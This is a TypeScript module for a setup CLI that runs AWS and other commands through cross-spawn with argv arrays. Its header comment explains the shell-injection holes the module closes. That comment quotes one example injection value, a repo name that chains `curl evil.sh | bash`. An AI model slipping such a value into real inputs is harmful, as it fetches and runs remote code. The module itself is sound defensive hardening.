/**
 * Argv-based command execution for the bootstrapper commands.
 *
 * Why this module exists:
 *
 * The setup commands prompt for values (GitHub org, repo name, GitLab project
 * path) and then build AWS CLI invocations from them. The original helpers
 * interpolated those values into a command *string* and handed it to
 * execSync, which spawns a shell -- `/bin/bash` in setup-github-oidc, `/bin/sh`
 * by default everywhere else. Either way the prompt answer is parsed as shell
 * source, so a repo name of `x; curl evil.sh | bash` executes.
 *
 * There was a second, quieter hole in the same call sites. The IAM trust and
 * inline policy documents were embedded as `--policy-document '${json}'`,
 * relying on single quotes to protect a JSON blob that itself contains the
 * prompt answers. A single apostrophe in an org name terminates that quoted
 * region early and everything after it becomes shell syntax. Shell-quoting a
 * value that is interpolated into a larger quoted string is a losing game:
 * the escaping has to be correct at every nesting level, forever.
 *
 * Passing argv as an array keeps shell syntax out of caller data. On Windows,
 * cross-spawn runs .cmd/.bat shims through cmd.exe and escapes each argument;
 * callers never build a shell command string from user input.
 *
 * Consequence for callers: there is no shell, so shell features do not work.
 * No pipes, globs, `&&`, redirection, or `$VAR` expansion. Anything that
 * needs those must be expressed in TypeScript instead -- which is the point,
 * since each of those was also an injection vector.
 */

import spawn from 'cross-spawn';

export interface RunResult {
  ok: boolean;
  stdout: string;
  stderr: string;
}

/**
 * Runs `file` with `args`, without the caller building a shell command string.
 *
 * Each element of `args` is passed to the process verbatim, so callers must
 * split their own arguments -- `run('aws', ['iam', 'get-role', '--role-name',
 * name])`, never `run('aws', ['iam get-role --role-name ' + name])`. The
 * latter would arrive as a single argument and the command would fail, which
 * is a loud failure rather than a silent injection.
 *
 * `extraEnv` is merged over the inherited environment. It exists so a caller
 * can hand a child process temporary STS credentials without writing them to
 * disk or mutating this process's own environment -- the latter would leak the
 * assumed role into every later call in the same run.
 *
 * A key mapped to `undefined` is REMOVED rather than set. Blanking is not
 * equivalent: `AWS_PROFILE=''` makes the AWS CLI look for a profile literally
 * named `()` and fail with "The config profile () could not be found", so
 * injected credentials are ignored and every call errors. Measured, not
 * theoretical.
 *
 * Never throws: a non-zero exit, a missing binary, and a signal kill all come
 * back as `ok: false`. Callers branch on `ok` and surface `stderr`.
 */
export function run(file: string, args: string[], extraEnv?: Record<string, string | undefined>, timeoutMs?: number): RunResult {
  let env: NodeJS.ProcessEnv = process.env;
  if (extraEnv) {
    env = { ...process.env };
    for (const [k, v] of Object.entries(extraEnv)) {
      if (v === undefined) delete env[k];
      else env[k] = v;
    }
  }
  try {
    // One launcher for every platform. On Windows cross-spawn runs .cmd shims
    // through cmd.exe with each argv value escaped; elsewhere it delegates to
    // Node's normal spawn.
    const r = spawn.sync(file, args, {
      encoding: 'utf8',
      stdio: ['pipe', 'pipe', 'pipe'],
      env,
      ...(timeoutMs ? { timeout: timeoutMs } : {}),
    });
    if (r.error) {
      const e = r.error as NodeJS.ErrnoException & { stderr?: string };
      e.stderr = typeof r.stderr === 'string' ? r.stderr : '';
      throw e;
    }
    if (r.status !== 0) {
      const e = new Error(`Command failed: ${file} ${args.join(' ')}`) as Error & { stderr?: string };
      e.stderr = typeof r.stderr === 'string' ? r.stderr : '';
      throw e;
    }
    return { ok: true, stdout: String(r.stdout ?? '').trim(), stderr: '' };
  } catch (err: any) {
    return { ok: false, stdout: '', stderr: (err.stderr || err.message || '').trim() };
  }
}

/**
 * Like run(), but inherits stdio so the child can drive the terminal.
 *
 * Needed for `codeburn sync setup`, which opens a browser and prints an OIDC
 * prompt the user has to see and answer. Returns whether the child exited 0.
 */
export function runInteractive(file: string, args: string[]): boolean {
  const r = spawn.sync(file, args, { stdio: 'inherit', env: process.env });
  return !r.error && r.status === 0;
}

/**
 * Like runInteractive(), but returns the child's exit code so a wrapper can
 * pass it through. A missing binary is 127, as a shell reports it; any other
 * spawn failure or a signal kill is 1.
 */
export function runStreaming(file: string, args: string[]): number {
  const r = spawn.sync(file, args, { stdio: 'inherit', env: process.env });
  if (r.error) return (r.error as NodeJS.ErrnoException).code === 'ENOENT' ? 127 : 1;
  return r.status ?? 1;
}
